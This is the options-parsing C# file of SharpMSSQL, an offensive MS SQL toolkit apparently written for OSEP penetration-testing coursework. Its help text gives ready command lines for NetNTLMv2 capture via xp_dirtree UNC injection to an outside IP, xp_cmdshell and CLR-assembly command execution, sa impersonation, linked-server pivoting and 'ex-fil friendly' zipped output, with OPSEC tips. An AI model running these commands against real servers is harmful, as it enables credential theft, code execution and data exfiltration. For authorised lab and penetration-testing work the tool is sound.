using System;
using System.Collections.Generic;

namespace SharpMSSQL
{
    /// <summary>
    /// CLI 選項 — 管線式架構
    ///
    /// 層次 (執行順序):
    ///   1. 連線 + 身份識別           &lt;server&gt; &lt;database&gt;
    ///   2. Credential 修飾 (選)      --impersonate &lt;login&gt;
    ///   3. Linked Server Chain (選)  -L &lt;hop1,hop2&gt;
    ///   4. Operation                 -M &lt;module&gt; 或 --sql &lt;query&gt;
    ///   5. Output Sink               --output csv|sqldump --output-file &lt;path&gt;
    ///   6. Stdout 控制               --no-stdout
    /// </summary>
    public class Options
    {
        // Positional (必要)
        public string Server;
        public string Database;

        // SQL Auth (選) — 無則用 Integrated Security (Kerberos / NTLM)
        public string User;               // -u / --user
        public string Password;           // -p / --password

        // Credential 層 (選)
        public string Impersonate;        // --impersonate <login>

        // Chain 層 (選)
        public List<string> ChainHops = new List<string>();  // -L <csv>

        // Operation 層
        public string Module;             // -M <name>
        public List<string> ModuleArgs = new List<string>();
        public string Sql;                // --sql <query>
        public string Command;            // -c <cmd>
        public string DllPath;            // --dll <path>
        public string MethodName;         // --method <name>

        // loaddll lifecycle (mutually exclusive). Default (none set) = one-shot.
        public bool LoadDllInit;          // --init
        public bool LoadDllExec;          // --exec
        public bool LoadDllClean;         // --clean

        // Output 層
        public string OutputFormat;       // --output csv|sqldump|json
        public string OutputFile;         // --output-file <path>
        public bool NoStdout;             // --no-stdout
        public bool Quiet;                // -q / --quiet — show only SQL result rows
        public bool Zip;                  // --zip
        public string ZipPassword;        // --zip <password> / --zip=<password>

        public static Options Parse(string[] args)
        {
            if (args == null) return null;

            var opt = new Options();
            var positional = new System.Collections.Generic.List<string>();

            int i = 0;
            while (i < args.Length)
            {
                string t = args[i];

                // --zip=<password> 前置處理 (switch 無法做前綴比對)
                if (t.StartsWith("--zip=", StringComparison.Ordinal))
                {
                    opt.Zip = true;
                    opt.ZipPassword = t.Substring("--zip=".Length);
                    i++;
                    continue;
                }

                switch (t)
                {
                    case "-u":
                    case "--user":
                        opt.User = Next(args, ref i);
                        break;
                    case "-p":
                    case "--password":
                        opt.Password = Next(args, ref i);
                        break;
                    case "-M":
                    case "--module":
                        opt.Module = Next(args, ref i);
                        break;
                    case "-L":
                    case "--link":
                    case "--chain":
                        opt.ChainHops = Chain.ParseHops(Next(args, ref i));
                        break;
                    case "--impersonate":
                    case "--as":
                        opt.Impersonate = Next(args, ref i);
                        break;
                    case "--sql":
                        opt.Sql = Next(args, ref i);
                        break;
                    case "-c":
                    case "--command":
                        opt.Command = Next(args, ref i);
                        break;
                    case "--dll":
                        opt.DllPath = Next(args, ref i);
                        break;
                    case "--method":
                        opt.MethodName = Next(args, ref i);
                        break;
                    case "--output":
                        opt.OutputFormat = Next(args, ref i);
                        break;
                    case "--output-file":
                    case "-o":
                        opt.OutputFile = Next(args, ref i);
                        break;
                    case "--no-stdout":
                        opt.NoStdout = true;
                        i++;
                        break;
                    case "-q":
                    case "--quiet":
                        opt.Quiet = true;
                        i++;
                        break;
                    case "--init":
                        opt.LoadDllInit = true;
                        i++;
                        break;
                    case "--exec":
                        opt.LoadDllExec = true;
                        i++;
                        break;
                    case "--clean":
                        opt.LoadDllClean = true;
                        i++;
                        break;
                    case "--zip":
                        opt.Zip = true;
                        // Optional password: 若下一個 arg 存在且不是 flag,就吃掉當密碼。
                        // 若要無密碼但 --zip 後面還有 positional,請用 --zip=<pw> 語法。
                        if (i + 1 < args.Length && !args[i + 1].StartsWith("-"))
                        {
                            opt.ZipPassword = args[i + 1];
                            i += 2;
                        }
                        else
                        {
                            i++;
                        }
                        break;
                    case "-h":
                    case "--help":
                        PrintShortHelp();
                        Environment.Exit(0);
                        break;
                    case "-hh":
                    case "--help-full":
                        PrintHelp();
                        Environment.Exit(0);
                        break;
                    default:
                        positional.Add(t);
                        i++;
                        break;
                }
            }

            // Positional[0] = server, [1] = database, [2+] = module args
            if (positional.Count < 2)
                throw new ArgumentException(
                    "missing positional arguments. Need <server> <database>.");
            opt.Server = positional[0];
            opt.Database = positional[1];
            for (int k = 2; k < positional.Count; k++) opt.ModuleArgs.Add(positional[k]);

            // SQL Auth validation — must have both or neither
            bool hasUser = !string.IsNullOrEmpty(opt.User);
            bool hasPwd  = !string.IsNullOrEmpty(opt.Password);
            if (hasUser != hasPwd)
                throw new ArgumentException(
                    "SQL Auth needs both -u <user> and -p <password> (or omit both for Kerberos).");

            // --zip validation — 一定要有輸出檔才有東西可以壓
            if (opt.Zip && string.IsNullOrEmpty(opt.OutputFile))
                throw new ArgumentException(
                    "--zip requires --output-file <path> (-o <path>). Nothing to zip otherwise.");

            // --- 向後相容:-M impersonate / -M linkedserver 的特殊處理 ---
            NormalizeLegacyModules(opt);

            return opt;
        }

        /// <summary>
        /// 舊語法轉成新管線語意:
        ///   -M impersonate sa       → --impersonate sa (無 operation)
        ///   -M impersonate          → operation = enum-impersonate (保留列舉功能)
        ///   -M linkedserver         → operation = enum-linkedserver (保留列舉功能)
        ///   -M linkedserver dc01 --sql X → -L dc01 --sql X
        ///   -M linkedserver dc01,hop --sql X → -L dc01,hop --sql X
        /// </summary>
        static void NormalizeLegacyModules(Options opt)
        {
            if (string.IsNullOrEmpty(opt.Module)) return;
            string m = opt.Module.ToLowerInvariant();

            if (m == "impersonate")
            {
                if (opt.ModuleArgs.Count > 0)
                {
                    // -M impersonate <login>  = --impersonate <login>
                    opt.Impersonate = opt.ModuleArgs[0];
                    opt.Module = null;
                    opt.ModuleArgs.RemoveAt(0);
                }
                else
                {
                    // -M impersonate (無 arg) = 列舉模式
                    opt.Module = "enum-impersonate";
                }
            }
            else if (m == "linkedserver" || m == "linkedservers")
            {
                if (opt.ModuleArgs.Count > 0)
                {
                    // -M linkedserver dc01[,hop] [--sql X] = -L dc01[,hop] [--sql X]
                    opt.ChainHops = Chain.ParseHops(opt.ModuleArgs[0]);
                    opt.Module = null;
                    opt.ModuleArgs.RemoveAt(0);
                }
                else
                {
                    opt.Module = "enum-linkedserver";
                }
            }
        }

        static string Next(string[] args, ref int i)
        {
            if (i + 1 >= args.Length)
                throw new ArgumentException("Flag " + args[i] + " requires a value");
            string v = args[i + 1];
            i += 2;
            return v;
        }

        public static void PrintShortHelp()
        {
            Console.WriteLine(@"
Usage:
  SharpMSSQL.exe [auth] <server> <database> [credential] [chain] [operation] [output]

Flags:
  [Auth]  (default: Integrated Security / Kerberos / NTLM)
    -u / --user <login>                SQL Auth username
    -p / --password <pwd>              SQL Auth password (visible in process list)

  [Credential]
    --impersonate <login>              EXECUTE AS LOGIN

  [Chain]
    -L <host[,host...]>                Linked-server chain (comma = multi-hop)
    --link / --chain                   Aliases of -L

  [Operation]
    --sql ""<query>""                    Run arbitrary SELECT
    -M xp_dirtree <UNC>                UNC injection (NetNTLMv2 capture)
    -M xp_cmdshell enable|disable|<cmd>
    -M sp_OACreate -c <cmd>            OLE automation (fire-and-forget)
    -M loaddll -c <arg>                Load built-in CLR cmdExec (one-shot)
    -M loaddll --init                  Init only (persist across runs)
    -M loaddll --exec -c <arg>         Exec only (assumes --init done)
    -M loaddll --clean                 Drop everything
    -M loaddll --dll <path> --method <name> -c <arg>   Load custom CLR DLL
    -M impersonate                     List impersonatable logins
                                       (+ --sql → auto EXECUTE AS the picked login)
    -M linkedserver                    List linked servers + probe remote identity/roles

  [Output]
    --output csv|sqldump               Output format
    -o <path> / --output-file <path>   Output file
    --no-stdout                        Suppress stdout (file-only)
    -q / --quiet                       Only print SQL result rows (no scaffold)
    --zip [password]                   Zip the output file (replaces original)
                                       no arg = unencrypted, arg = PKZIP encrypted
                                       Alt syntax: --zip=<password>

  [Help]
    -h  / --help                       This short reference
    -hh / --help-full                  Full help with examples

Minimal example:
  SharpMSSQL.exe dc01.corp1.com master
");
        }

        public static void PrintHelp()
        {
            Console.WriteLine(@"SharpMSSQL — OSEP Module 17 MS SQL in AD toolkit (pipeline architecture)

USAGE
  SharpMSSQL.exe [auth] <server> <database> [credential] [chain] [operation] [output]

  Flags can appear in any order; the first two positional args are the
  target <server> and <database>.

ARCHITECTURE
  [Auth] ─→ Credential ─→ Linked Server Chain ─→ Operation ─→ Output ─→ Stdout

  Every layer is optional and composable. Any operation runs through the
  active credential and chain context.

FLAGS

  [Auth]  (default: Integrated Security — current Windows Kerberos / NTLM)
  -u / --user <login>         SQL Server authentication username.
  -p / --password <pwd>       SQL Server authentication password.
                              ! Visible on the command line (process list,
                              event log, shell history). Use for lab work;
                              prefer Kerberos for anything else.
                              Pass both -u and -p, or neither.

  [Credential]
  --impersonate <login>       EXECUTE AS LOGIN = '<login>', applied to every
                              subsequent operation (auto-REVERTed on exit).
  --as <login>                Alias of --impersonate.

  [Chain]
  -L dc01                     Single-hop linked server.
  -L dc01,appsrv01            Multi-hop (each hop auto-doubles quotes).
  --link / --chain            Aliases of -L.

  [Operation]  (no -M → identity probe; add --sql to run a query)
  --sql ""SELECT ...""          Arbitrary SELECT (wrapped with OPENQUERY on chain).
  -M xp_dirtree <UNC>         UNC injection (wrapped with EXEC...AT on chain).
  -M xp_cmdshell enable|disable|<cmd>
                              Toggle or execute a shell command.
  -M sp_OACreate -c <cmd>     OLE automation (fire-and-forget, no stdout).
  -M loaddll -c <arg>         One-shot: init + exec + clean (atomic, no residue).
  -M loaddll --dll <path> --method <name> -c <arg>
                              Load a custom CLR DLL and invoke <method>.

  [loaddll lifecycle — split one-shot into persistent stages]
  -M loaddll --init           Stage 1. CREATE ASSEMBLY + PROCEDURE only.
                              Persists in msdb until --clean. Lets you run
                              many --exec commands in the same session
                              without paying the ~10 RTT setup each time.
  -M loaddll --exec -c <arg>  Stage 2. Just EXEC the cmdExec procedure.
                              Fails with a clear message if --init hasn't run.
                              ~1 RTT per command.
  -M loaddll --clean          Stage 3. DROP PROCEDURE + ASSEMBLY (sweeps any
                              leftover cmdexec CLR identity too).

  [Enumeration (standalone modules)]
  -M impersonate              List logins the current user can IMPERSONATE.
                              If followed by --sql, automatically EXECUTE AS the
                              best candidate (sa preferred) before running it —
                              i.e. same as `--impersonate sa --sql ...`.
  -M linkedserver             List linked servers. For each one, also probes
                              the remote via OPENQUERY to show:
                                - remote identity (SYSTEM_USER on the other end)
                                - remote db user (USER_NAME)
                                - remote server-role membership
                                  (sysadmin / serveradmin / securityadmin / dbcreator)
                                - rpc_out / data_access flags
                              When remote sysadmin is reached, prints a
                              PIVOT CANDIDATES summary with a copy-pasteable
                              `-L <chain>` command (auth flags preserved).
                              Rich text by default; adds a 10-col tabular row
                              when --output or -q is set (CSV/sqldump capture).

  [Output]
  --output csv|sqldump        Output format.
  --output-file <path>  / -o  Output file path.
  --no-stdout                 Suppress stdout (use with --output for file-only).
  -q / --quiet                Suppress all scaffold / info lines. Print only
                              SQL result rows: no ""Auth success"", no ""[*]""
                              progress, no column headers, no ""---- stdout ----""
                              banner. Multi-column rows are TAB-separated so
                              you can pipe to grep/awk. Errors still go to
                              stderr. Combines with --output.
  --zip [password]            Post-process: wrap --output-file in a .zip,
                              delete the original. Written as <output-file>.zip.
                                 no arg   → unencrypted (just compression)
                                 with arg → traditional PKZIP (ZipCrypto)
                                            encryption. Weak crypto but any
                                            unzipper (7-Zip, WinRAR, Windows
                                            Explorer) can extract it.
                              Alt syntax: --zip=<password> (unambiguous).
                              ! Password visible on the command line.
                              ! Put --zip near the end, or use --zip=<pw>,
                                otherwise a non-flag token after --zip is
                                consumed as the password.

  [Help]
  -h  / --help                Short reference (flags only).
  -hh / --help-full           This full help with examples.

EXAMPLES

  # 1. Connection + identity probe (Kerberos, current Windows user)
  SharpMSSQL.exe dc01.corp1.com master

  # 1b. Same but with SQL Auth
  SharpMSSQL.exe -u sa -p Passw0rd! dc01.corp1.com master

  # 2. Arbitrary SQL
  SharpMSSQL.exe dc01.corp1.com master --sql ""SELECT @@VERSION""

  # 3. UNC injection (capture NetNTLMv2 with Responder)
  SharpMSSQL.exe dc01.corp1.com master -M xp_dirtree ""\\192.168.119.120\test""

  # 4. xp_cmdshell
  SharpMSSQL.exe dc01.corp1.com master -M xp_cmdshell enable
  SharpMSSQL.exe dc01.corp1.com master -M xp_cmdshell ""whoami""
  SharpMSSQL.exe dc01.corp1.com master -M xp_cmdshell disable

  # 5. Pipeline combo: impersonate sa + chain + xp_cmdshell
  SharpMSSQL.exe appsrv01 master --impersonate sa -L dc01 -M xp_cmdshell ""whoami""

  # 6. Multi-hop chain (Come Home To Me loopback)
  SharpMSSQL.exe appsrv01 master -L dc01,appsrv01 --sql ""SELECT SYSTEM_USER""

  # 7. CSV output (stdout + file)
  SharpMSSQL.exe dc01 master --sql ""SELECT * FROM sys.databases"" --output csv -o dbs.csv

  # 8. File-only output (no stdout)
  SharpMSSQL.exe dc01 master --sql ""..."" --output sqldump -o dump.sql --no-stdout

  # 8b. Wrap output in a password-protected .zip (ex-fil friendly)
  SharpMSSQL.exe dc01 master --sql ""SELECT * FROM users"" `
      --output csv -o out.csv --zip=S3cr3t!
  #   → produces out.csv.zip (encrypted), out.csv removed
  #   To get unencrypted: --zip  (no password)

  # 9. Enumeration (standalone)
  SharpMSSQL.exe dc01 master -M impersonate
  SharpMSSQL.exe dc01 master -M linkedserver

  # 10. Enumerate + auto-impersonate the best login, then run --sql
  SharpMSSQL.exe dc01 master -M impersonate --sql ""SELECT SYSTEM_USER""
  # Equivalent to:
  SharpMSSQL.exe dc01 master --impersonate sa --sql ""SELECT SYSTEM_USER""

  # 11. loaddll lifecycle — many commands against one persistent assembly
  SharpMSSQL.exe dc01 master --impersonate sa -M loaddll --init
  SharpMSSQL.exe dc01 master --impersonate sa -M loaddll --exec -c ""whoami""
  SharpMSSQL.exe dc01 master --impersonate sa -M loaddll --exec -c ""net user /domain""
  SharpMSSQL.exe dc01 master --impersonate sa -M loaddll --clean
  #  !! OPSEC: between --init and --clean, msdb..sys.assemblies shows cmdexec.
  #     For a single hit prefer one-shot (`-c <cmd>` with no mode flag).

BACKWARD COMPATIBILITY
  -M impersonate sa                ≡  --impersonate sa
  -M linkedserver dc01 --sql X     ≡  -L dc01 --sql X
  -M linkedserver dc01,hop --sql X ≡  -L dc01,hop --sql X
");
        }
    }
}
